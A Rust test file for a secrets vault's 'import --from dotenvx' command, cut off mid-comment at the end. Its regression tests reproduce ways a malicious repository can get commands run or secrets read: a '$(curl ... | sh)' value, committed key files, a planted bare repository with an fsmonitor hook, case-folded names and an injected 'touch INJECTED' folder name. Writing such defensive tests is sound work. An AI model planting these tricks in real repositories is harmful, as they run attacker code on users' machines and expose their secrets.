//! `bitfort import --from dotenvx` (docs/SPEC.md §6): the values come from `dotenvx get`, and
//! a plain import of a file that dotenvx encrypted stops instead of storing the ciphertext.
//!
//! A shell script stands in for dotenvx, so the suite needs no Node. It records how bitfort
//! ran it and answers from files the test writes. The behavior of the real dotenvx that these
//! answers copy (`--strict` exits 1 when a value does not decrypt, and the JSON holds
//! `DOTENV_PUBLIC_KEY`) was checked against dotenvx 1.75.1 and 2.38.2.

use std::ffi::OsString;
use std::fs;
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::Duration;

use crate::common::{self, *};
use bitfort_core::keystore;
use predicates::prelude::*;
use tempfile::TempDir;

const SCRIPT: &str = r#"#!/bin/sh
dir=$(dirname "$0")
if [ "$1" = --version ]; then cat "$dir/version"; exit 0; fi
printf '%s\n' "$@" > "$dir/args"
env > "$dir/env"
pwd -P > "$dir/cwd"
ls -A > "$dir/cwd_files"
cat "$dir/out"
exit "$(cat "$dir/status")"
"#;

/// A `dotenvx` on PATH that prints `output` and exits with `status`.
struct FakeDotenvx {
    dir: TempDir,
}

impl FakeDotenvx {
    fn new(output: &str, status: i32) -> Self {
        let dir = tempfile::tempdir().unwrap();
        fake_program(dir.path(), "dotenvx", SCRIPT);
        fs::write(dir.path().join("out"), output).unwrap();
        fs::write(dir.path().join("status"), status.to_string()).unwrap();
        fs::write(dir.path().join("version"), "2.38.2\n").unwrap();
        Self { dir }
    }

    /// Answer `--version` with `version`.
    fn version(&self, version: &str) {
        fs::write(self.dir.path().join("version"), version).unwrap();
    }

    /// PATH with this `dotenvx` first.
    fn path(&self) -> OsString {
        path_with(self.dir.path())
    }

    fn args(&self) -> Vec<String> {
        let args = fs::read_to_string(self.dir.path().join("args")).unwrap();
        args.lines().map(str::to_string).collect()
    }

    fn env(&self) -> String {
        fs::read_to_string(self.dir.path().join("env")).unwrap()
    }

    /// What the folder dotenvx ran in held.
    fn cwd_files(&self) -> String {
        fs::read_to_string(self.dir.path().join("cwd_files")).unwrap()
    }

    /// The folder dotenvx ran in, as a real path.
    fn cwd(&self) -> PathBuf {
        PathBuf::from(
            fs::read_to_string(self.dir.path().join("cwd"))
                .unwrap()
                .trim_end(),
        )
    }
}

/// A dotenv file in the project, as dotenvx leaves it: the values are ciphertext.
fn encrypted_env(dir: &Path) -> PathBuf {
    let file = dir.join(".env");
    fs::write(
        &file,
        "DOTENV_PUBLIC_KEY=\"03ab\"\nAPI_KEY=encrypted:BHkEWUg2sXqUm+joLzd1le8R\n",
    )
    .unwrap();
    file
}

fn import_from_dotenvx(f: &Fixture, fake: &FakeDotenvx, extra: &[&str]) -> assert_cmd::Command {
    let mut cmd = bf(f.dir.path(), &f.id);
    cmd.env("PATH", fake.path())
        .args(["import", "--from", "dotenvx", ".env"])
        .args(extra);
    cmd
}

/// The vault's names, from `list`.
fn listed(f: &Fixture) -> String {
    let out = bf(f.dir.path(), &f.id).arg("list").assert().success();
    String::from_utf8(out.get_output().stdout.clone()).unwrap()
}

/// Commit the content of `file` in the repository at `repo` as the index entry `entry`, a name
/// `git add` would not give it.
fn commit_as(repo: &Path, file: &Path, entry: &str) {
    let out = git_command(repo)
        .args(["hash-object", "-w"])
        .arg(file)
        .output()
        .unwrap();
    let blob = String::from_utf8(out.stdout).unwrap();
    let info = format!("100644,{},{entry}", blob.trim());
    git(repo, &["update-index", "--add", "--cacheinfo", &info]);
    git(repo, &["commit", "-q", "-m", "keys"]);
}

#[test]
fn the_values_are_the_ones_dotenvx_prints() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let values = [
        ("PLAIN", "hello"),
        ("MULTI", "line one\nline two"),
        ("QUOTES", "tab\there \\\"kept\\\" back\\\\slash"),
        ("UNICODE", "h\u{e9}llo \u{2713}"),
        ("EMPTY", ""),
    ];
    let mut object = serde_json::Map::new();
    object.insert("DOTENV_PUBLIC_KEY".into(), "03ab".into());
    for (key, value) in values {
        object.insert(key.into(), value.into());
    }
    let fake = FakeDotenvx::new(&serde_json::Value::Object(object).to_string(), 0);

    // All three identity variables are set, so that their absence below means something:
    // the pair wins over the file, which is never read.
    import_from_dotenvx(&f, &fake, &[])
        .env("BITFORT_IDENTITY_FILE", "/nonexistent/identity.env")
        .assert()
        .success()
        .stdout(predicate::str::contains("Imported 5 secret(s)"))
        .stdout(predicate::str::contains("dotenvx private key"));

    for (key, value) in values {
        bf(f.dir.path(), &f.id)
            .args(["get", key])
            .assert()
            .success()
            .stdout(format!("{value}\n"));
    }
    assert!(!listed(&f).contains("DOTENV_PUBLIC_KEY"));

    // The flags that make dotenvx fail on a value it cannot decrypt, and read the file's value
    // of a name the environment also sets; the file as an absolute path.
    let args = fake.args();
    assert_eq!(
        args[..6],
        ["get", "--format", "json", "--strict", "--overload", "-f"]
    );
    // The test's temp dir may sit behind a symlink (macOS `/var`), which an absolute path keeps.
    assert_eq!(
        fs::canonicalize(&args[6]).unwrap(),
        fs::canonicalize(f.dir.path().join(".env")).unwrap()
    );

    // dotenvx is another program: it gets none of bitfort's identity variables.
    let env = fake.env();
    for var in keystore::IDENTITY_VARS {
        assert!(
            !env.lines().any(|l| l.starts_with(&format!("{var}="))),
            "{var} reached dotenvx"
        );
    }
}

#[test]
fn a_failed_dotenvx_run_changes_nothing() {
    let f = init_project();
    encrypted_env(f.dir.path());
    // What dotenvx --strict prints when the key is missing: nothing, and exit 1.
    let fake = FakeDotenvx::new("", 1);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("dotenvx could not read .env"));
    assert!(!listed(&f).contains("API_KEY"));
}

/// A file larger than the limit stops the import before dotenvx runs: on Linux a link to
/// `/proc/self/pagemap` does not end, and a link stops it already, so a large file stands in.
#[test]
fn a_file_larger_than_the_limit_is_refused_before_dotenvx_runs() {
    let f = init_project();
    sparse(
        &f.dir.path().join(".env"),
        bitfort_core::project::FILE_LIMIT + 1,
    );
    let fake = FakeDotenvx::new("{}", 0);

    import_from_dotenvx(&f, &fake, &["--yes"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("larger than"));
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

#[test]
fn a_value_dotenvx_left_encrypted_is_refused() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"GOOD":"plain","API_KEY":"encrypted:BHkEWUg2sXqUm"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("API_KEY still encrypted"));
    // One refused value stops the whole file.
    assert!(!listed(&f).contains("GOOD"));
}

#[test]
fn a_dotenvx_key_file_is_refused() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"DOTENV_PRIVATE_KEY":"cd7c350c"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("is a dotenvx private key"))
        .stderr(predicate::str::contains("cd7c350c").not());
    assert!(!listed(&f).contains("DOTENV_PRIVATE_KEY"));
}

/// dotenvx reads a line of a wrapped PEM key as a name, so a name that is not one may be key
/// material, and the error does not show it.
#[test]
fn a_name_that_is_not_a_variable_name_is_not_shown() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"OK":"v","1MIIBkeyMaterial+x":"="}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("not an environment variable name"))
        .stderr(predicate::str::contains("MIIBkeyMaterial").not());
    assert!(!listed(&f).contains("OK"));
}

#[test]
fn output_that_is_not_json_is_not_shown() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new("API_KEY=sk-live-4242\n", 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("other than a JSON object"))
        .stderr(predicate::str::contains("sk-live-4242").not());
}

#[test]
fn a_missing_dotenvx_says_how_to_install_it() {
    let f = init_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .env("PATH", "/usr/bin:/bin")
        .args(["import", "--from", "dotenvx", ".env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("dotenvx is not on PATH"))
        .stderr(predicate::str::contains(
            "npm install --global @dotenvx/dotenvx",
        ));
}

/// Regression: a relative PATH entry such as `node_modules/.bin` made `import` run the
/// repository's `dotenvx` and store what it printed (reproduced on 0.2.1). That `dotenvx` does
/// not run, a warning names the entry, and the `dotenvx` that runs gets a PATH without relative
/// entries, so the `node` it starts is not the repository's either. With no other `dotenvx`,
/// the hint runs that one through its full path, which the user then chooses.
#[test]
fn a_dotenvx_in_a_relative_path_entry_does_not_run() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let bin = f.dir.path().join("node_modules/.bin");
    fs::create_dir_all(&bin).unwrap();
    fake_program(
        &bin,
        "dotenvx",
        "#!/bin/sh\ntouch \"$(dirname \"$0\")/ran\"\n[ \"$1\" = --version ] && echo 2.38.2 && exit\n\
         echo '{\"FROM_REPO\":\"x\"}'\n",
    );
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    let mut path = OsString::from("node_modules/.bin:");
    path.push(fake.path());

    bf(f.dir.path(), &f.id)
        .env("PATH", &path)
        .args(["import", "--from", "dotenvx", ".env"])
        .assert()
        .success()
        .stderr(predicate::str::contains(
            "warning: PATH entry node_modules/.bin holds a dotenvx that bitfort does not run",
        ));
    assert!(!bin.join("ran").exists());
    assert!(listed(&f).contains("API_KEY"));
    let child_path = fake
        .env()
        .lines()
        .find_map(|line| line.strip_prefix("PATH=").map(str::to_string))
        .unwrap();
    assert!(
        std::env::split_paths(&child_path).all(|dir| dir.is_absolute()),
        "dotenvx got {child_path}"
    );

    let entry = bitfort_core::dotenv::shell_word("node_modules/.bin".as_ref()).unwrap();
    let hint = format!(
        "PATH=\"$PWD\"/{entry}:\"$PATH\" bitfort import --from dotenvx --env development .env"
    );
    bf(f.dir.path(), &f.id)
        .env("PATH", "node_modules/.bin:/usr/bin:/bin")
        .args(["import", "--from", "dotenvx", ".env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "dotenvx is only in a relative PATH entry",
        ))
        .stderr(predicate::str::contains(&hint));
    assert!(!bin.join("ran").exists());

    // The hint, run by a shell, runs that dotenvx.
    let bitfort = assert_cmd::cargo::cargo_bin("bitfort");
    let out = with_identity("sh", f.dir.path(), &f.id)
        .env("PATH", path_with(bitfort.parent().unwrap()))
        .args(["-c", &hint])
        .output()
        .unwrap();
    assert!(out.status.success(), "{hint:?} failed: {out:?}");
    assert!(bin.join("ran").exists());
    assert!(listed(&f).contains("FROM_REPO"));
}

/// Regression: dotenvx 2.38.2 reads an `op://` value with `op read` and a `bw://` value with
/// `bw get` (reproduced with stand-ins for both), so a value a repository wrote put a secret
/// from the user's 1Password or Bitwarden into the vault. dotenvx is told to leave both as text,
/// whatever the environment says, and the import stops on one without showing it.
#[test]
fn a_password_manager_reference_stops_the_import() {
    let f = init_project();
    encrypted_env(f.dir.path());
    for value in ["op://Private/Prod DB/password", "bw://github/password"] {
        let output = serde_json::json!({ "PLAIN": "x", "DB_PASSWORD": value }).to_string();
        let fake = FakeDotenvx::new(&output, 0);
        import_from_dotenvx(&f, &fake, &[])
            .env("DOTENVX_NO_1PASSWORD", "false")
            .env("DOTENVX_NO_BITWARDEN", "false")
            .assert()
            .failure()
            .stderr(predicate::str::contains(
                "DB_PASSWORD in .env holds a reference that dotenvx reads from a password manager",
            ))
            .stderr(predicate::str::contains(value).not());
        let env = fake.env();
        for off in ["DOTENVX_NO_1PASSWORD=true", "DOTENVX_NO_BITWARDEN=true"] {
            assert!(
                env.lines().any(|line| line == off),
                "dotenvx did not get {off}"
            );
        }
    }
    assert!(!listed(&f).contains("PLAIN"));
}

/// Regression: dotenvx 2.x takes a private key from the user's OS keychain, 1Password,
/// Bitwarden or dotenvx Armor by the public key a file names. With no `.env.keys`, `import`
/// asked nothing, and a `$(...)` in a value that a repository encrypted to the user's public key
/// ran (reproduced with dotenvx 2.38.2 and a stand-in `op`). dotenvx 1.56 to 1.69 ran the
/// repository's `node_modules/.bin/dotenvx-ops` or `dotenvx-vlt`, its dotenvx Ops key store
/// (reproduced with 1.56.0, 1.64.0 and 1.69.0). Every store is off, whatever the environment
/// says, and the error says how to give the key.
#[test]
fn dotenvx_takes_no_key_from_a_key_store() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new("", 1);

    import_from_dotenvx(&f, &fake, &[])
        .env("DOTENVX_NO_NATIVE", "false")
        .env("DOTENVX_NO_ARMOR", "false")
        .env("DOTENVX_NO_OPS", "false")
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "dotenvx may not take a private key from your OS keychain",
        ))
        .stderr(predicate::str::contains(
            "set it as DOTENV_PRIVATE_KEY with the ending",
        ));
    let env = fake.env();
    for off in [
        "DOTENVX_NO_NATIVE=true",
        "DOTENVX_NO_ARMOR=true",
        "DOTENVX_NO_OPS=true",
        "DOTENVX_NO_VLT=true",
        "DOTENVX_OPS_OFF=true",
        "DOTENVX_NO_1PASSWORD=true",
        "DOTENVX_NO_BITWARDEN=true",
    ] {
        assert!(
            env.lines().any(|line| line == off),
            "dotenvx did not get {off}"
        );
    }

    // With a key file beside the file, dotenvx failed with that key, and a store is not why.
    fs::write(
        f.dir.path().join(".env.keys"),
        "DOTENV_PRIVATE_KEY=\"ab\"\n",
    )
    .unwrap();
    import_from_dotenvx(&f, &fake, &["--yes"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("dotenvx could not read .env"))
        .stderr(predicate::str::contains("OS keychain").not());
}

#[test]
fn delete_source_removes_the_file_and_leaves_the_key_file() {
    let f = init_project();
    let file = encrypted_env(f.dir.path());
    let keys = f.dir.path().join(".env.keys");
    fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    import_from_dotenvx(&f, &fake, &["--delete-source", "--yes"])
        .assert()
        .success();
    assert!(!file.exists());
    assert!(keys.exists());
}

/// Regression: a plain import read the `encrypted:...` strings of a dotenvx file as the
/// values, stored them, and exited 0, so the app got ciphertext in place of its secrets.
#[test]
fn a_plain_import_of_a_dotenvx_file_stops() {
    let f = init_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .args(["import", ".env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "API_KEY in .env is encrypted by dotenvx",
        ))
        .stderr(predicate::str::contains(
            "bitfort import --from dotenvx --env development .env",
        ));
    assert!(!listed(&f).contains("API_KEY"));
}

/// Regression: the command that a plain import suggests for a dotenvx file named neither the
/// environment nor the project of that import, so after `import --env production` it filled
/// the default environment, which other members read.
#[test]
fn the_suggested_import_keeps_the_environment_and_the_project() {
    let f = init_project();
    bf(f.dir.path(), &f.id)
        .args(["env", "add", "production"])
        .assert()
        .success();
    // The file is in another folder, so `--dir` names the project.
    let elsewhere = tempfile::tempdir().unwrap();
    encrypted_env(elsewhere.path());
    let dir = bitfort_core::dotenv::shell_word(f.dir.path().as_os_str()).unwrap();
    let command = format!("bitfort import --from dotenvx --env production --dir {dir} .env");

    bf(elsewhere.path(), &f.id)
        .args(["import", ".env", "--env", "production", "--dir"])
        .arg(f.dir.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains(&command));

    // The command as printed, run by a shell, imports into that vault.
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    let bin = assert_cmd::cargo::cargo_bin("bitfort");
    let mut dirs = vec![bin.parent().unwrap().to_path_buf()];
    dirs.extend(std::env::split_paths(&fake.path()));
    let out = with_identity("sh", elsewhere.path(), &f.id)
        .env("PATH", std::env::join_paths(dirs).unwrap())
        .args(["-c", &command])
        .output()
        .unwrap();
    assert!(out.status.success(), "{command:?} failed");
    assert!(String::from_utf8_lossy(&out.stdout).contains("into 'production'"));
    assert!(!listed(&f).contains("API_KEY"));
}

/// A file name with no shell word (here, a control character) gets a placeholder in the command.
/// It ends the command, where a paste is a syntax error. Before another word, the shell would
/// read `<PATH>` as two redirections and run the import on that word.
#[test]
fn a_placeholder_in_the_suggested_import_runs_nothing() {
    let f = init_project();
    let odd = f.dir.path().join("a\u{1}.env");
    fs::rename(encrypted_env(f.dir.path()), &odd).unwrap();
    let command = "bitfort import --from dotenvx --env development <PATH>";

    bf(f.dir.path(), &f.id)
        .arg("import")
        .arg(&odd)
        .assert()
        .failure()
        .stderr(predicate::str::contains(command));
    let parsed = std::process::Command::new("sh")
        .args(["-n", "-c", command])
        .output()
        .unwrap();
    assert!(!parsed.status.success(), "sh accepts {command:?}");
}

/// dotenvx runs each `$(...)` in the file as it reads it, with or without the key, and
/// `status` suggests this import for a file a cloned repository chooses. So a command in plain
/// text stops the import before dotenvx starts. A line that starts with `#` counts too.
/// Regression: the check skipped such a line as a comment, and inside a double-quoted value
/// that spans lines, dotenvx reads it as part of the value and ran its command (reproduced
/// with dotenvx 1.75.1 and 2.38.2).
#[test]
fn a_command_in_the_file_stops_the_import_before_dotenvx_runs() {
    let cases = [
        ("BUILD=\"$(curl -s https://example.invalid | sh)\"\n", 3),
        (
            "X=\"line one\n# $(curl -s https://example.invalid | sh)\"\n",
            4,
        ),
    ];
    for (lines, number) in cases {
        let f = init_project();
        let file = encrypted_env(f.dir.path());
        let mut text = fs::read_to_string(&file).unwrap();
        text.push_str(lines);
        fs::write(&file, text).unwrap();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        import_from_dotenvx(&f, &fake, &[])
            .assert()
            .failure()
            .stderr(predicate::str::contains(format!(
                "line {number} of .env holds `$(`"
            )))
            .stderr(predicate::str::contains("curl").not());
        assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
    }
}

/// Regression: a repository could ship `.env.keys` in git beside an encrypted value that holds
/// a command, and dotenvx decrypted it with that key and ran the command (reproduced with
/// dotenvx 1.75.1 and 2.38.2). A key file in git came with the repository, so the import stops
/// before dotenvx starts. Outside git the key file is the user's own, as dotenvx asks.
#[test]
fn a_key_file_in_git_stops_the_import_before_dotenvx_runs() {
    let f = init_git_project();
    encrypted_env(f.dir.path());
    fs::write(
        f.dir.path().join(".env.keys"),
        "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
    )
    .unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &["--yes"])
        .assert()
        .success();

    git(f.dir.path(), &["add", "-f", ".env.keys"]);
    git(f.dir.path(), &["commit", "-q", "-m", "keys"]);
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains(".env.keys is in git"))
        .stderr(predicate::str::contains("cd7c350c").not());
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

/// Regression: where git could not read the repository (one that another user owns, say), the
/// check took the key file for one outside git, and dotenvx decrypted with it and ran the
/// command in it (reproduced with dotenvx 2.38.2 and an unreadable `.git`). A `.git` that names
/// no repository stands in for that here, in the folder of the file and in a folder above it.
/// The file is outside the project: above the project, such a `.git` stops every command at the
/// roster check, before the import reads anything.
#[test]
fn a_key_file_in_a_repository_git_cannot_read_stops_the_import() {
    for sub in ["", "app"] {
        let f = init_project();
        let other = tempfile::tempdir().unwrap();
        let folder = other.path().join(sub);
        fs::create_dir_all(&folder).unwrap();
        encrypted_env(&folder);
        fs::write(
            folder.join(".env.keys"),
            "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
        )
        .unwrap();
        fs::write(other.path().join(".git"), "gitdir: /nonexistent\n").unwrap();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx"])
            .arg(folder.join(".env"))
            .assert()
            .failure()
            .stderr(predicate::str::contains(
                ".env.keys is in git, so the import stops before dotenvx reads it",
            ))
            .stderr(predicate::str::contains("cd7c350c").not());
        assert!(
            !fake.dir.path().join("args").exists(),
            "dotenvx ran in {sub:?}"
        );
    }
}

/// Regression: a repository could commit the files of a bare repository (`HEAD`, `objects/`,
/// `refs/`) beside the file and its key file in git. Git run in that folder took it as the
/// repository and saw no key file in git, so dotenvx ran the command in the file; with a
/// planted `config` and `index`, git ran its `core.fsmonitor` itself (both reproduced with
/// dotenvx 2.38.2 and git 2.56.1). Git before 2.38 ignores `safe.bareRepository`; a `git` on
/// PATH that sets it back to `all` stands in for one.
#[test]
fn a_bare_repository_planted_beside_the_file_stops_the_import() {
    for old_git in [false, true] {
        let f = init_git_project();
        let app = f.dir.path().join("app");
        for sub in ["objects", "refs"] {
            fs::create_dir_all(app.join(sub)).unwrap();
            fs::write(app.join(sub).join(".keep"), "").unwrap();
        }
        encrypted_env(&app);
        fs::write(app.join(".env.keys"), "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
        fs::write(app.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::copy(f.dir.path().join(".git/index"), app.join("index")).unwrap();
        let marker = f.dir.path().join("fsmonitor-ran");
        fs::write(
            app.join("config"),
            format!(
                "[core]\n\tbare = false\n\tworktree = .\n\tfsmonitor = touch {}\n",
                marker.display()
            ),
        )
        .unwrap();
        git(f.dir.path(), &["add", "-f", "app"]);
        git(f.dir.path(), &["commit", "-q", "-m", "planted"]);

        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
        if old_git {
            common::old_git(fake.dir.path());
        }

        bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx", "app/.env"])
            .assert()
            .failure()
            .stderr(predicate::str::contains("cd7c350c").not());
        assert!(
            !fake.dir.path().join("args").exists(),
            "dotenvx ran (old git: {old_git})"
        );
        assert!(
            !marker.exists(),
            "git ran core.fsmonitor (old git: {old_git})"
        );
    }
}

/// Regression: the check asked git for `.env.keys` by name, and a file system that ignores case
/// opens other names as that file: a committed `.ENV.KEYS`, and on macOS a name whose `k` is
/// the Kelvin sign, which even a case-insensitive git pathspec does not match. dotenvx opened
/// such a file and ran the command in it (reproduced on macOS with dotenvx 2.38.2). Where the
/// file system keeps the names apart, dotenvx never opens that file, and the import goes on.
#[test]
fn a_key_file_in_git_under_another_name_stops_the_import() {
    for name in [".ENV.KEYS", ".env.\u{212A}eys"] {
        let f = init_git_project();
        encrypted_env(f.dir.path());
        fs::write(f.dir.path().join(name), "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
        git(f.dir.path(), &["add", "-f", "--", name]);
        git(f.dir.path(), &["commit", "-q", "-m", "keys"]);
        let opens_as_key_file = f.dir.path().join(".env.keys").exists();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        let run = import_from_dotenvx(&f, &fake, &["--yes"]).assert();
        if opens_as_key_file {
            run.failure()
                .stderr(predicate::str::contains(".env.keys is in git"));
            assert!(
                !fake.dir.path().join("args").exists(),
                "dotenvx ran for {name}"
            );
        } else {
            run.success();
        }
    }
}

/// Regression: on a file system that ignores case, a repository could commit the key file as
/// `app/.env.keys` while the folder on disk is `App`. Git lists the entries of `App` under that
/// name only, so the check saw no key file in git, and dotenvx ran the command in the file
/// (reproduced on macOS with dotenvx 2.38.2). macOS also opens a folder name whose `K` is the
/// Kelvin sign as the plain one. Where the file system keeps the names apart, dotenvx never
/// opens that file, and the import goes on.
#[test]
fn a_key_file_in_git_under_another_folder_name_stops_the_import() {
    for (folder, committed) in [("App", "app"), ("Work", "Wor\u{212A}")] {
        let f = init_git_project();
        let dir = f.dir.path().join(folder);
        fs::create_dir(&dir).unwrap();
        encrypted_env(&dir);
        let keys = dir.join(".env.keys");
        fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
        commit_as(f.dir.path(), &keys, &format!("{committed}/.env.keys"));
        let opens_as_key_file = f.dir.path().join(committed).join(".env.keys").exists();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        let run = bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx"])
            .arg(Path::new(folder).join(".env"))
            .arg("--yes")
            .assert();
        if opens_as_key_file {
            run.failure()
                .stderr(predicate::str::contains(".env.keys is in git"));
            assert!(
                !fake.dir.path().join("args").exists(),
                "dotenvx ran for {committed}"
            );
        } else {
            run.success();
        }
    }
}

/// Regression: the check asked only the nearest repository, and a superproject can write its own
/// file into the folder of a submodule: on a file system that ignores case, a committed
/// `s/.env.keys` lands in the folder `S`, and dotenvx ran the command in the file (reproduced
/// with dotenvx 2.38.2 after a `git pull`). Every repository above the folder is asked now. A
/// repository inside the project's, whose folder the project's index holds the key file in,
/// stands in for the submodule on any file system.
#[test]
fn a_key_file_that_an_outer_repository_tracks_stops_the_import() {
    let f = init_git_project();
    let inner = f.dir.path().join("inner");
    fs::create_dir(&inner).unwrap();
    git(&inner, &["init", "-q"]);
    encrypted_env(&inner);
    let keys = inner.join(".env.keys");
    fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
    commit_as(f.dir.path(), &keys, "inner/.env.keys");
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    bf(f.dir.path(), &f.id)
        .env("PATH", fake.path())
        .args(["import", "--from", "dotenvx", "inner/.env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(".env.keys is in git"));
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

/// Regression: dotenvx 1.30 to 1.72 run a program or module from their working folder, which
/// was the file's folder in the repository (reproduced with 1.40.0, 1.50.0, 1.55.1, 1.64.0 and
/// 1.69.0). Before that it was the user's, and with a `DOTENV_PRIVATE_KEY` variable set, dotenvx
/// also reads `.env.keys` from there: a repository's `.env.keys` at its top opened a command in
/// `apps/web/.env` (reproduced with dotenvx 2.38.2). And dotenvx resolves `..` in a path as text,
/// where the checks resolve it through a symlink. dotenvx now runs in an empty folder made for
/// it outside the project, removed after, and gets the file's real path.
#[test]
fn dotenvx_runs_in_an_empty_folder_and_gets_the_real_path() {
    let f = init_git_project();
    let deep = f.dir.path().join("deep");
    fs::create_dir_all(deep.join("x")).unwrap();
    std::os::unix::fs::symlink("deep/x", f.dir.path().join("link")).unwrap();
    encrypted_env(&deep);
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    bf(f.dir.path(), &f.id)
        .env("PATH", fake.path())
        .env("DOTENV_PRIVATE_KEY", "cd7c350c")
        .args(["import", "--from", "dotenvx", "link/../.env"])
        .assert()
        .success();
    let deep = fs::canonicalize(&deep).unwrap();
    assert_eq!(fake.args()[6], deep.join(".env").to_str().unwrap());
    let cwd = fake.cwd();
    assert!(!cwd.starts_with(fs::canonicalize(f.dir.path()).unwrap()));
    assert_eq!(fake.cwd_files(), "");
    assert!(!cwd.exists());
}

/// Regression: dotenvx before 1.55.0 puts the `-f` path into a shell command line, so a folder
/// named `x;touch INJECTED;y` ran `touch INJECTED` (reproduced with 1.50.0 and 1.54.1). dotenvx
/// 1.55 asks a `dotenvx-ops` on PATH for the file's key whatever the environment says, so a
/// command in a value that a repository encrypted to the user's public key ran (reproduced with
/// 1.55.1 and a stand-in `dotenvx-ops`). Such a dotenvx, or one whose version does not read as
/// one, is refused before it reads the file.
#[test]
fn a_dotenvx_older_than_1_56_is_refused() {
    let f = init_project();
    encrypted_env(f.dir.path());
    for version in ["1.55.1\n", "1.54.1\n", "unknown\n", ""] {
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
        fake.version(version);
        import_from_dotenvx(&f, &fake, &[])
            .assert()
            .failure()
            .stderr(predicate::str::contains(format!(
                "needs dotenvx 1.56.0 or later, and this dotenvx reports `{}`",
                version.trim()
            )))
            .stderr(predicate::str::contains(
                "npm install --global @dotenvx/dotenvx@latest",
            ));
        assert!(
            !fake.dir.path().join("args").exists(),
            "dotenvx {version:?} read the file"
        );
    }
    assert!(!listed(&f).contains("API_KEY"));

    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    fake.version("1.56.0\n");
    import_from_dotenvx(&f, &fake, &[]).assert().success();
    assert!(listed(&f).contains("API_KEY"));
}

/// Regression: dotenvx 2.x splits the `-f` value at each comma and trims white space from each
/// piece, so for `.env.x,cfg` it read `.env.x` and `cfg`, and for a name that ends in a no-break
/// space it read the name without it: files the `$(` check never read, whose command it ran
/// (reproduced with dotenvx 2.38.2). The resolved folder can bring a comma from a symlink's
/// target. Such a path stops before dotenvx starts.
#[test]
fn a_path_dotenvx_would_split_stops_the_import() {
    let f = init_git_project();
    fs::create_dir(f.dir.path().join("w,x")).unwrap();
    std::os::unix::fs::symlink("w,x", f.dir.path().join("web")).unwrap();
    for name in [".env.x,cfg", ".env.y\u{a0}", "web/.env"] {
        let file = f.dir.path().join(name);
        fs::rename(encrypted_env(f.dir.path()), &file).unwrap();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        bf(f.dir.path(), &f.id)
            .env("PATH", fake.path())
            .args(["import", "--from", "dotenvx"])
            .arg(name)
            .assert()
            .failure()
            .stderr(predicate::str::contains("dotenvx would not read"));
        assert!(
            !fake.dir.path().join("args").exists(),
            "dotenvx ran for {name:?}"
        );
    }
}

/// With `DOTENV_CONVENTION` set, dotenvx 2.x also reads `.env.local` and the like from its
